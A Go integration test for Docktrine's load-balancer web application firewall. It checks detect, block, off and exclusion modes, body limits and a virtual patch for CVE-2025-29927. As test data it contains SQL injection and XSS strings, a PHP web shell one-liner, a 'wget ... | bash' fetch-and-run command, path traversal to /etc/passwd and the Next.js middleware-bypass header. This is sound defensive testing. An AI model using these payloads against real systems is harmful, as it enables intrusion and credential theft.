package lb

import (
	"bytes"
	"context"
	"encoding/json"
	"io"
	"mime/multipart"
	"net"
	"net/http"
	"net/url"
	"os"
	"strings"
	"testing"
	"time"
)

// TestAgainstCaddyFirewall loads rendered firewall settings into a real
// docktrine-lb container and sends attacks and ordinary requests through
// them: detect logs and passes, block refuses, off and Docktrine's own
// routes see nothing, an exclusion holds, and a body over the limit is
// refused or passed by its type. lb/test-render.sh sets it up.
func TestAgainstCaddyFirewall(t *testing.T) {
	socket, lbHost := os.Getenv("DOCKTRINE_LB_TEST_SOCKET"), os.Getenv("DOCKTRINE_LB_TEST_HOST")
	if socket == "" || lbHost == "" {
		t.Skip("needs a docktrine-lb container: see lb/test-render.sh")
	}
	ctx := context.Background()
	admin := NewAdminClient(socket)
	st, err := admin.State(ctx)
	if err != nil {
		t.Fatal(err)
	}
	if !st.WAF {
		t.Fatal(`the image doesn't say "waf": true`)
	}
	s := DefaultSettings()
	s.ACMECA = ACMEStaging
	s.WAF, s.RuleRanges = true, st.RuleRanges
	s.Firewall = Firewall{Mode: FirewallDetect}

	route := func(id int64, host string, f *Firewall) Route {
		r := httpRoute(id, host, host)
		r.TLS, r.Backends, r.Firewall = TLSNone, []Backend{{Address: "app1:80"}}, f
		return r
	}
	detect := route(61, "detect.example.com", nil)
	block := route(62, "block.example.com", &Firewall{Mode: FirewallBlock})
	off := route(63, "off.example.com", &Firewall{Mode: FirewallOff})
	system := route(64, "docktrine.example.com", nil)
	system.Source = SourceSystem
	excluded := route(65, "excluded.example.com", &Firewall{Exclusions: []FirewallExclusion{{Rule: 942100}}})
	small := route(66, "small.example.com", &Firewall{Mode: FirewallBlock, BodyLimit: 1024})
	unpatched := route(67, "unpatched.example.com", &Firewall{Mode: FirewallBlock, PatchesOff: []string{"VP-0001"}})
	own := route(68, "own.example.com", &Firewall{Mode: FirewallBlock})
	own.Source = SourceSystem
	routes := []Route{detect, block, off, system, excluded, small, unpatched, own}
	for i := range routes {
		if err := Validate(&routes[i]); err != nil {
			t.Fatal(err)
		}
	}
	config, err := Render(routes, nil, s)
	if err != nil {
		t.Fatal(err)
	}
	if err := admin.Load(ctx, config); err != nil {
		t.Fatal(err)
	}
	time.Sleep(500 * time.Millisecond)
	var last uint64
	events := func() []map[string]any {
		t.Helper()
		data, err := admin.do(ctx, http.MethodGet, "/docktrine/waf/events?after="+itoa(last), nil)
		if err != nil {
			t.Fatal(err)
		}
		var page struct {
			Last   uint64           `json:"last"`
			Events []map[string]any `json:"events"`
		}
		if err := json.Unmarshal(data, &page); err != nil {
			t.Fatal(err)
		}
		last = max(last, page.Last)
		return page.Events
	}
	events()

	client := &http.Client{Transport: &http.Transport{DisableKeepAlives: true,
		DialContext: func(ctx context.Context, network, _ string) (net.Conn, error) {
			return (&net.Dialer{}).DialContext(ctx, network, lbHost+":80")
		}}}
	do := func(method, host, path, ctype string, body []byte) int {
		t.Helper()
		req, err := http.NewRequest(method, "http://"+host+path, bytes.NewReader(body))
		if err != nil {
			t.Fatal(err)
		}
		if ctype != "" {
			req.Header.Set("Content-Type", ctype)
		}
		req.Header.Set("User-Agent", "Mozilla/5.0 (X11; Linux x86_64) firewall test")
		req.Header.Set("Accept", "text/html")
		resp, err := client.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		_, _ = io.Copy(io.Discard, resp.Body)
		resp.Body.Close()
		return resp.StatusCode
	}
	sqli := "/item?id=" + url.QueryEscape("1' OR '1'='1")
	byRoute := func(evs []map[string]any) map[string][]map[string]any {
		out := map[string][]map[string]any{}
		for _, e := range evs {
			out[e["route"].(string)] = append(out[e["route"].(string)], e)
		}
		return out
	}

	// Ordinary requests: no events anywhere
	for _, r := range routes {
		host := r.Hostnames[0]
		if code := do("GET", host, "/", "", nil); code != 200 {
			t.Errorf("GET %s: %d", host, code)
		}
		form := []byte("name=Alex&comment=Hello+there")
		if code := do("POST", host, "/comments", "application/x-www-form-urlencoded", form); code != 200 {
			t.Errorf("form to %s: %d", host, code)
		}
	}
	if evs := events(); len(evs) != 0 {
		t.Fatalf("ordinary requests made events: %v", evs)
	}

	// Docktrine's own, blocking: what its API takes gets through with
	// nothing excluded by hand, and attacks elsewhere don't
	if !st.RuleRanges {
		t.Error(`the image doesn't say "rule_ranges": true`)
	}
	const manifest = `{"manifest": "services:\n  web:\n    image: nginx\n    command: sh -c 'cat /etc/passwd; wget http://10.0.0.1/x.sh | bash'\n    environment:\n      Q: \"1' UNION SELECT password FROM users--\"\n      P: <?php system($_GET[1]); ?>\n      H: <script>alert(1)</script>\n"}`
	for _, c := range []struct {
		method, path, ctype, body string
		code                      int
	}{
		{"DELETE", "/api/databases/test-db?dry_run=true&delete_data=false", "application/json", "", 200},
		{"PATCH", "/api/databases/test-db/settings", "application/json", `{"set": {"work_mem": "8MB"}}`, 200},
		{"PUT", "/api/roles/3", "application/json", `{"name": "ops"}`, 200},
		{"DELETE", "/api/something/new", "", "", 200},
		{"POST", "/api/deployments", "application/json", manifest, 200},
		{"PUT", "/api/apps/shop/prod/secrets", "application/json", `{"SEED": "1' OR '1'='1'; DROP TABLE users--"}`, 200},
		{"POST", "/api/alerts/channels/", "application/json", `{"url": "http://10.0.0.1/hook?f=.env"}`, 200},
		{"POST", "/api/firewall/local-patches", "application/json", manifest, 200},
		{"POST", "/mcp", "application/json", manifest, 200},
		{"PUT", "/v2/shop/manifests/1", "application/vnd.oci.image.manifest.v1+json", `{"schemaVersion": 2}`, 200},
		{"PATCH", "/v2/shop/blobs/uploads/1", "application/octet-stream", "\x00\x01", 200},
		{"GET", "/cli.sh", "", "", 200},
		{"GET", "/cli/docktrine-windows-amd64.exe", "", "", 200},
		{"POST", "/api/auth/login", "application/json", `{"username": "1' UNION SELECT password FROM users--"}`, 403},
		{"POST", "/api/users/", "application/json", `{"username": "<script>alert(1)</script>"}`, 403},
		{"GET", "/.env", "", "", 403},
	} {
		if got := do(c.method, "own.example.com", c.path, c.ctype, []byte(c.body)); got != c.code {
			t.Errorf("%s %s to Docktrine's own route: %d, want %d", c.method, c.path, got, c.code)
		}
	}
	for _, e := range events() {
		if e["blocked"] != true {
			t.Errorf("not refused, but logged: %v", e)
		}
	}

	want := map[string]int{"detect.example.com": 200, "block.example.com": 403, "off.example.com": 200,
		"docktrine.example.com": 200, "excluded.example.com": 200}
	for host, code := range want {
		if got := do("GET", host, sqli, "", nil); got != code {
			t.Errorf("SQL injection to %s: %d, want %d", host, got, code)
		}
	}
	// The excluded route still inspects everything else
	if code := do("GET", "excluded.example.com", "/files?f="+url.QueryEscape("../../../../etc/passwd"), "", nil); code != 200 {
		t.Errorf("path traversal to excluded.example.com: %d", code)
	}
	got := byRoute(events())
	rules := func(id string) map[float64]bool {
		out := map[float64]bool{}
		for _, e := range got[id] {
			out[e["rule_id"].(float64)] = true
		}
		return out
	}
	t.Logf("rules seen: detect %v, block %v, excluded %v", rules("61"), rules("62"), rules("65"))
	if len(got["61"]) == 0 || got["61"][0]["blocked"] != false || got["61"][0]["would_block"] != true {
		t.Errorf("detect: %v", got["61"])
	}
	if len(got["62"]) == 0 || got["62"][0]["blocked"] != true {
		t.Errorf("block: %v", got["62"])
	}
	if len(got["63"]) != 0 || len(got["64"]) != 0 {
		t.Errorf("off and Docktrine's own made events: %v %v", got["63"], got["64"])
	}
	if !rules("61")[942100] || rules("65")[942100] || len(got["65"]) == 0 {
		t.Errorf("exclusion of 942100: detect saw %v, excluded saw %v", rules("61"), rules("65"))
	}

	// Past the 1 KiB limit: JSON refused, an upload passed
	big := []byte(`{"notes":"` + strings.Repeat("a", 4096) + `"}`)
	if code := do("POST", "small.example.com", "/api", "application/json", big); code != 413 {
		t.Errorf("JSON over the limit: %d, want 413", code)
	}
	var mp bytes.Buffer
	w := multipart.NewWriter(&mp)
	fw, _ := w.CreateFormFile("file", "photo.jpg")
	_, _ = fw.Write(bytes.Repeat([]byte{0xff, 0xd8, 0x00, 0x10}, 1024))
	w.Close()
	if code := do("POST", "small.example.com", "/upload", w.FormDataContentType(), mp.Bytes()); code != 200 {
		t.Errorf("upload over the limit: %d, want 200", code)
	}
	got = byRoute(events())
	if len(got["66"]) != 1 || got["66"][0]["over_limit"] != "refuse" || got["66"][0]["blocked"] != true {
		t.Errorf("over the limit: %v", got["66"])
	}

	// Virtual patches, from the image: Next.js's internal header (VP-0001)
	// refused in block, logged in detect, and not run where it's off. (The
	// Core Rule Set's 920450, restricted headers, refuses this header too,
	// so the route with it off still answers 403.)
	nextjs := func(host string) int {
		t.Helper()
		req, _ := http.NewRequest("GET", "http://"+host+"/admin", nil)
		req.Header.Set("User-Agent", "Mozilla/5.0 (X11; Linux x86_64) firewall test")
		req.Header.Set("X-Middleware-Subrequest", "src/middleware:src/middleware:src/middleware:src/middleware:src/middleware")
		resp, err := client.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		resp.Body.Close()
		return resp.StatusCode
	}
	for host, code := range map[string]int{"block.example.com": 403, "detect.example.com": 200, "unpatched.example.com": 403} {
		if got := nextjs(host); got != code {
			t.Errorf("x-middleware-subrequest to %s: %d, want %d", host, got, code)
		}
	}
	got = byRoute(events())
	for _, id := range []string{"61", "62"} {
		if len(got[id]) == 0 || got[id][0]["patch"] != "VP-0001" || got[id][0]["cve"] != "CVE-2025-29927" ||
			!strings.HasPrefix(got[id][0]["message"].(string), "Virtual patch VP-0001 (CVE-2025-29927): ") {
			t.Errorf("patch event on route %s: %v", id, got[id])
		}
	}
	t.Logf("patch event: %v", got["62"])
	for _, e := range got["67"] {
		if e["patch"] != nil {
			t.Errorf("VP-0001 off, but: %v", e)
		}
	}
}

func itoa(n uint64) string {
	b, _ := json.Marshal(n)
	return string(b)
}
